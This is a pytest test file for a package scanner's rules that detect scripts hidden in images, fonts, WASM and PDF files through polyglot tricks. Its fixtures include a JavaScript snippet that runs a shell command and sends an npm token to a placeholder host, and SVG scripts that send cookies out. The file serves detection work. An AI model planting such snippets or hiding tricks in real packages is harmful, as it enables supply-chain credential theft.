"""`static.format-mismatch` (step 4 W7, decision 0033), and the polyglot probes of
`scratch-step4/bypass-ideas/scripts/polyglot2.py` against it and `static.disguised-file`.

Fixtures are inert and built here: a few bytes of real format structure, and short script
texts that only name capabilities (`example.invalid` hosts). Nothing here runs.
"""

from __future__ import annotations

import base64
import hashlib
import struct
import zlib
from collections.abc import Mapping

import pytest

from kitsunox.core.models import PackageVersionRef, PublishInfo, Severity, VersionSnapshot
from kitsunox.ecosystems.npm.rules.artifact import RULES as NPM_ARTIFACT_RULES
from kitsunox.rules import format_mismatch
from kitsunox.rules.format_mismatch import (
    MAX_FINDINGS,
    MAX_RUNS,
    FormatMismatch,
    inspect,
    svg_document,
    svg_script,
)
from kitsunox.util.archive import ArtifactTree, OmittedFile

JS = (
    b'\nconst cp=require("child_process"); const h=require("https");\n'
    b'function go(){ cp.exec("id"); fetch("https://example.invalid",{body:process.env.NPM_TOKEN}) }'
    b"\ngo();\n"
)
QUIET_JS = b"\nconst a = 1;\nmodule.exports = function add(b) { return a + b; };\n"


def noise(n: int) -> bytes:
    """`n` fixed bytes that look random (a SHA-256 chain): no format, mostly unprintable."""
    out = b""
    while len(out) < n:
        out += hashlib.sha256(out[-32:] or b"seed").digest()
    return out[:n]


def chunk(kind: bytes, data: bytes) -> bytes:
    return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", zlib.crc32(kind + data))


PNG = (
    b"\x89PNG\r\n\x1a\n"
    + chunk(b"IHDR", struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0))
    + chunk(b"IDAT", zlib.compress(b"\0\0\0\0"))
    + chunk(b"IEND", b"")
)
GIF = (
    b"GIF89a\x01\x00\x01\x00\x00\x00\x00"
    + b"\x2c\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02\x44\x01\x00"
    + b"\x3b"
)
# A WOFF2 font: its header (2,048 bytes, one table, 1,998 bytes of compressed data), a table
# directory of one `head` entry (flags 1, origLength 54) and the compressed data.
FONT = (
    b"wOF2\x00\x01\x00\x00"
    + struct.pack(">IHHII", 2048, 1, 0, 54, 1998)
    + bytes(24)
    + b"\x01\x36"
    + noise(1998)
)
WASM = b"\x00asm\x01\x00\x00\x00" + b"\x01\x04\x01\x60\x00\x00"
PDF = b"%PDF-1.4\n1 0 obj<<>>endobj\ntrailer<<>>\n%%EOF\n"
ELF = b"\x7fELF\x02\x01\x01" + noise(500)
SNAP = VersionSnapshot(
    ref=PackageVersionRef(ecosystem="npm", name="kx", version="1.0.0"),
    publish=PublishInfo(),
    manifest={},
)
RULE_IDS = ("static.disguised-file", "static.format-mismatch")


def found(files: Mapping[str, bytes]) -> list[tuple[str, Severity, str]]:
    """The two rules' findings, as the npm artifact rules run them."""
    return [
        (f.rule_id, f.severity, f.explanation)
        for rule in NPM_ARTIFACT_RULES
        if rule.id in RULE_IDS
        for f in rule.evaluate_artifact(SNAP, files)
    ]


def mismatch(files: Mapping[str, bytes]) -> list[tuple[Severity, str, str]]:
    return [
        (f.severity, f.evidence[0].path or "", f.explanation)
        for f in FormatMismatch().evaluate_artifact(SNAP, files)
    ]


# The polyglot2.py probes: (case, path, content, the rule that catches it, its severity).
PROBES = [
    ("JS named .woff2", "a/f.woff2", JS, "static.disguised-file", Severity.HIGH),
    (
        "wOF2 magic, then a JS comment trick",
        "a/f.woff2",
        b"wOF2/*" + b"*/=1;" + JS,
        "static.disguised-file",
        Severity.HIGH,
    ),
    ("a real font, JS appended", "a/f.woff2", FONT + JS, "static.format-mismatch", Severity.HIGH),
    (
        "random bytes after wOF2 magic, JS appended",
        "a/f.woff2",
        b"wOF2\0\1\0\0" + noise(20000) + JS,
        "static.format-mismatch",
        Severity.HIGH,
    ),
    ("a PNG, JS appended", "a/i.png", PNG + JS, "static.format-mismatch", Severity.HIGH),
    (
        "random bytes after PNG magic, JS appended",
        "a/i.png",
        b"\x89PNG\r\n\x1a\n" + noise(5000) + JS,
        "static.format-mismatch",
        Severity.HIGH,
    ),
    (
        "a PNG, JS in a tEXt chunk",
        "a/i.png",
        PNG[:33] + chunk(b"tEXt", b"Comment\0" + JS * 3) + PNG[33:],
        "static.format-mismatch",
        Severity.MEDIUM,
    ),
    ("GIF89a=1; then JS", "a/i.gif", b"GIF89a=1;" + JS, "static.disguised-file", Severity.HIGH),
    ("a GIF, JS appended", "a/i.gif", GIF + JS, "static.format-mismatch", Severity.HIGH),
    (
        "a PNG, a ZIP appended",
        "a/i.png",
        PNG + b"PK\x03\x04" + noise(500) + b"PK\x05\x06" + bytes(18),
        "static.format-mismatch",
        Severity.MEDIUM,
    ),
    (
        "an SVG with a script, named .png",
        "a/i.png",
        b"<svg><script>" + JS + b"</script></svg>",
        "static.format-mismatch",
        Severity.HIGH,
    ),
    (
        "an SVG with a script, named .svg",
        "a/i.svg",
        b"<svg xmlns='http://www.w3.org/2000/svg'><script>" + JS + b"</script></svg>",
        "static.format-mismatch",
        Severity.MEDIUM,
    ),
    ("one NUL, .woff2", "a/f.woff2", b"/*\0*/" + JS, "static.disguised-file", Severity.HIGH),
    ("ELF named .js", "lib/a.js", ELF, "static.disguised-file", Severity.HIGH),
    ("ELF named .txt", "lib/a.txt", ELF, "static.disguised-file", Severity.HIGH),
    ("ELF named .png", "a/i.png", ELF, "static.disguised-file", Severity.HIGH),
    ("WASM, JS appended", "a/m.wasm", WASM + JS, "static.format-mismatch", Severity.HIGH),
    ("PDF, JS after %%EOF", "a/d.pdf", PDF + JS, "static.format-mismatch", Severity.HIGH),
]


@pytest.mark.parametrize(
    ("path", "content", "rule", "severity"),
    [probe[1:] for probe in PROBES],
    ids=[probe[0] for probe in PROBES],
)
def test_the_polyglot_probes_are_caught_once(
    path: str, content: bytes, rule: str, severity: Severity
) -> None:
    ((rule_id, found_severity, _),) = found({path: content, "index.js": b"1"})
    assert (rule_id, found_severity) == (rule, severity)


@pytest.mark.parametrize("path", ["a/s.css", "a/s.foo"])
def test_script_text_under_a_text_name_is_left_to_stage_3(path: str) -> None:
    """The two probes no format check sees: JavaScript named `.css` or `.foo` is text under a
    text name (step 4 W8 parses files a `require` loads, whatever their name)."""
    assert found({path: JS}) == []


def test_a_png_with_a_few_trailing_bytes_is_info() -> None:
    ((severity, path, why),) = mismatch({"img/a.png": PNG + b"abcd"})
    assert (severity, path) == (Severity.INFO, "img/a.png")
    assert why == f"`img/a.png` is a PNG image, but 4 other bytes follow its end (byte {len(PNG)})."
    assert mismatch({"img/a.png": PNG + b"\x00\x00\r\n"}) == []  # padding


def test_a_trailing_script_says_where_and_what_it_uses() -> None:
    ((severity, _, why),) = mismatch({"img/a.png": PNG + b"\n\n" + JS})
    assert severity is Severity.HIGH
    assert "JavaScript code that uses process execution" in why
    assert f"follows after its end (byte {len(PNG) + 3}, {len(JS.strip())} bytes)" in why


def test_a_trailing_script_without_capabilities_is_medium() -> None:
    ((severity, _, _),) = mismatch({"img/a.gif": GIF + QUIET_JS})
    assert severity is Severity.MEDIUM


def test_a_trailing_program_is_high() -> None:
    ((severity, _, why),) = mismatch({"fonts/a.woff2": FONT + ELF})
    assert severity is Severity.HIGH and "an ELF program follows" in why


def test_a_trailing_base64_script_is_read() -> None:
    ((severity, _, why),) = mismatch({"img/a.png": PNG + base64.b64encode(JS)})
    assert severity is Severity.HIGH and "(base64-encoded)" in why


def test_a_broken_structure_that_is_a_quiet_script_is_medium() -> None:
    ((severity, _, why),) = mismatch({"img/a.png": b"\x89PNG\r\n\x1a\n" + QUIET_JS * 4})
    assert severity is Severity.MEDIUM
    assert why.startswith("`img/a.png` starts like a PNG image, but its structure breaks (")
    assert "its bytes from byte 4 are JavaScript code." in why


def test_a_broken_structure_ending_in_a_script_is_caught_there() -> None:
    content = b"\x89PNG\r\n\x1a\n" + bytes(range(256)) * 4 + JS
    ((severity, _, why),) = mismatch({"img/a.png": content})
    assert severity is Severity.HIGH
    assert "its bytes from byte" in why


def test_a_broken_structure_that_is_no_script_is_nothing() -> None:
    assert mismatch({"img/a.png": b"\x89PNG\r\n\x1a\n" + noise(3000)}) == []
    assert mismatch({"img/a.png": PNG[:-6]}) == []  # a truncated image


def test_wasm_bindgen_glue_inside_a_module_gives_nothing() -> None:
    """Rust modules built with wasm-bindgen hold their JavaScript glue's text in a data
    section: script text inside a module is never looked for."""
    glue = b"function __wbg_adapter(arg0) { const ret = getObject(arg0); return ret; }\n"
    glue = (glue + b"module.exports.__wbindgen_throw = function(a) { throw new Error(a); };") * 4
    segment = b"\x01\x00\x41\x00\x0b" + bytes([len(glue) & 0x7F | 0x80, len(glue) >> 7]) + glue
    data = b"\x0b" + bytes([len(segment) & 0x7F | 0x80, len(segment) >> 7]) + segment
    module = WASM + data
    assert mismatch({"pkg/glue_bg.wasm": module}) == []
    assert found({"pkg/glue_bg.wasm": module}) == []


def test_a_java_class_gives_nothing() -> None:
    java = b"\xca\xfe\xba\xbe\x00\x00\x00\x34" + noise(400) + b"java/lang/Object" + noise(100)
    assert found({"com/example/A.class": java}) == []


def test_text_under_a_text_name_that_starts_like_a_format_is_text() -> None:
    notes = b"GIF89a is a format.\nconst a = require('x');\nfunction f() { return a; }\n"
    assert mismatch({"docs/notes.txt": notes, "README": b"true " + JS}) == []


def test_svg_scripts_by_name() -> None:
    svg = b"<?xml version='1.0'?>\n<!-- logo -->\n<svg viewBox='0 0 1 1'><script>"
    quiet = svg + b"document.title = 'x';</script></svg>"
    loud = svg + b"fetch('https://example.invalid/' + document.cookie);</script></svg>"
    assert [s for s, _, _ in mismatch({"a.svg": quiet})] == [Severity.LOW]
    assert [s for s, _, _ in mismatch({"a.svg": loud})] == [Severity.MEDIUM]
    assert [s for s, _, _ in mismatch({"a.html": loud})] == [Severity.MEDIUM]
    assert [s for s, _, _ in mismatch({"a.png": quiet})] == [Severity.HIGH]
    ((_, _, why),) = mismatch({"img/a": quiet})
    assert why.startswith("`img/a` is an SVG image under the name `.` that runs a script")
    ((_, _, why),) = mismatch({"a.svg": loud})
    assert "under an SVG name that runs a script that uses network" in why
    ((_, _, why),) = mismatch({"a.xml": quiet})
    assert "under a markup name" in why


def test_an_svg_without_a_script_or_a_page_with_an_inline_svg_is_nothing() -> None:
    assert mismatch({"a.svg": b"<svg><rect/></svg>"}) == []
    page = b"<!-- page -->\n<!DOCTYPE html><html><svg></svg><script>fetch('/x')</script></html>"
    assert mismatch({"a.html": page}) == []


@pytest.mark.parametrize(
    ("content", "expected"),
    [
        (b"<svg/>", True),
        (b"\xef\xbb\xbf  <SVG xmlns='x'>", True),
        (b"<?xml version='1.0'?><!DOCTYPE svg PUBLIC 'x'><svg:svg>", True),
        (b"<!-- never closed <svg>", False),
        (b"<svgfoo>", False),
        (b"<html><svg>", False),
        (b"", False),
    ],
)
def test_svg_document(content: bytes, expected: bool) -> None:
    assert svg_document(content) is expected


def test_a_huge_svg_is_not_read(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(format_mismatch, "MAX_WALK_BYTES", 10)
    assert svg_script(b"<svg><script>x</script></svg>") is None


def test_embedded_runs_past_the_limit_are_read_joined() -> None:
    """The first `MAX_RUNS` printable runs are read one by one, the rest joined (fix loop F6:
    until then decoy runs hid a script after them). In a chunk that holds no text (here an
    unknown ancillary `prVt`), only the runs say where a script is."""
    runs = b"".join(b"\x00" + b"a" * 300 for _ in range(MAX_RUNS)) + b"\x00" + JS * 3
    image = PNG[:33] + chunk(b"prVt", runs) + PNG[33:]
    ((severity, _, why),) = mismatch({"a.png": image})
    assert severity is Severity.MEDIUM and "its bytes hold JavaScript code" in why
    assert mismatch({"a.png": PNG[:33] + chunk(b"tEXt", JS * 3) + PNG[33:]}) != []
    plain = b"".join(b"\x00" + b"a" * 300 for _ in range(MAX_RUNS * 2))
    assert mismatch({"a.png": PNG[:33] + chunk(b"prVt", plain) + PNG[33:]}) == []


def test_a_file_disguised_file_reports_is_left_to_it() -> None:
    gif = b"GIF89a=1;" + JS
    assert mismatch({"a.gif": gif}) == []
    assert [f[0] for f in found({"a.gif": gif})] == ["static.disguised-file"]


def test_results_are_cached_by_content(monkeypatch: pytest.MonkeyPatch) -> None:
    calls: list[int] = []

    def counted(content: bytes) -> object:
        calls.append(len(content))
        return inspect(content)

    monkeypatch.setattr(format_mismatch, "inspect", counted)
    rule = FormatMismatch()
    rule.cache.entries = 1
    for _ in range(3):
        rule.evaluate_artifact(SNAP, {"a.png": PNG + JS, "b.png": PNG + JS})
    assert len(calls) == 1
    rule.evaluate_artifact(SNAP, {"c.png": GIF + JS})
    rule.evaluate_artifact(SNAP, {"a.png": PNG + JS})
    assert len(calls) == 3  # one entry: the PNG was dropped for the GIF


def test_findings_are_capped_most_severe_first() -> None:
    files = {f"img/{i}.png": PNG + b"abcd" for i in range(MAX_FINDINGS + 2)}
    files["img/z.png"] = PNG + JS
    got = mismatch(files)
    assert len(got) == MAX_FINDINGS
    assert got[0][:2] == (Severity.HIGH, "img/z.png")


def test_a_partial_read_s_omitted_files_are_not_walked() -> None:
    tree = ArtifactTree(
        files={"index.js": b"1"},
        omitted=(
            OmittedFile(
                path="a.png", size=9, sha256="ab" * 32, mode=0o644, reason="binary", head=PNG
            ),
        ),
    )
    assert mismatch(tree) == []


def test_an_interactive_svg_s_namespace_url_is_no_network() -> None:
    # Review fix: a flame graph's `createElementNS("http://www.w3.org/2000/svg", ...)` read as
    # "network" (any `http://` URL), so a plain `.svg` was MEDIUM on every release.
    script = (
        b'var svgns = "http://www.w3.org/2000/svg";\n'
        b'var r = document.createElementNS(svgns, "rect");\n'
        b'r.setAttributeNS("http://www.w3.org/1999/xlink", "href", "#a");\n'
        b"function s(e){return e|sh}\n"  # minified code, not a shell pipe
    )
    svg = b"<svg xmlns='http://www.w3.org/2000/svg'><script><![CDATA[" + script
    found = svg_script(svg + b"]]></script></svg>")
    assert found is not None and found.capabilities == ()
    assert [s for s, _, _ in mismatch({"docs/flamegraph.svg": svg + b"]]></script></svg>"})] == [
        Severity.LOW
    ]
    loud = svg + b'fetch("https://example.invalid/c?" + document.cookie)]]></script></svg>'
    assert [s for s, _, _ in mismatch({"docs/flamegraph.svg": loud})] == [Severity.MEDIUM]


def test_the_global_object_lookup_is_no_dynamic_code() -> None:
    svg = b"<svg><script>var g = this || new Function('return this')();</script></svg>"
    found = svg_script(svg)
    assert found is not None and found.capabilities == ()
    run = svg_script(b"<svg><script>new Function(location.hash.slice(1))();</script></svg>")
    assert run is not None and run.capabilities == (("dynamic code", "new Function("),)
